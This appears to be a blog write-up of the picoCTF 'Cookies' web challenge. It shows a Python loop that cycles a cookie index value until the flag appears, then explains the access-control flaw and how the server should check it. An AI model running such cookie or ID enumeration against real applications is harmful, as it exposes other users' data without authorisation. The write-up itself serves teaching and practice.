---
title: "picoCTF: COOKIES"
subtitle: "picoCTF · Web Exploitation"
date: 2026-12-02T09:00:00+01:00
description: "The page stored a cookie called name with value 0. I changed it by hand a few times, then wrote a tiny loop to find the right value."
tags: ["picoctf", "ctf", "web", "cookies", "python"]
aliases: ["/posts/picoctf-cookies/"]
draft: false
---
|  |  |
| --- | --- |
| **Platform** | picoCTF |
| **Category** | Web Exploitation |
| **Skills** | Cookie tampering, Python requests |

## Overview

This challenge has a search box and a cookie that looks like an index. The page changes when the cookie changes.

## Finding the cookie

I typed something like `snickerdoodle` in the search box and submitted. The response came back with a cookie:

```text
name=0
```

The page content looked like it was selecting a cookie by number. Changing the value to `1` gave a different result. The challenge said the flag was in one of the cookies.

Doing that by hand is slow, so I wrote a small Python loop:

```python
import requests

url = "http://<challenge-host>/check"

for i in range(30):
    cookies = {"name": str(i)}
    response = requests.get(url, cookies=cookies)
    if "picoCTF{" in response.text:
        print(f"Found at value: {i}")
        start = response.text.find("picoCTF{")
        end = response.text.find("}", start)
        print(response.text[start:end + 1])
        break
```

The loop found the flag at value `18`.

## Why this works

The application trusted the cookie value and returned the corresponding record. It did not check whether the user was supposed to see that record.

The integer range was small enough to brute force, but the bug is not the small range. The bug is that a client-controlled value decided which data came back.

## What I take from it

- When a cookie or parameter is an index, test nearby values and watch the response content.
- Automate repeating changes with `requests` or Burp Intruder. A loop is usually faster and easier to re-run.
- The server should verify that the authenticated user can access the record the cookie points to.

## What I'd do differently next time

I would run the loop over a wider range and include a delay or rate limit check. In a real app, the value might be a database ID much larger than 30.

Challenge: [picoCTF](https://picoctf.org/)
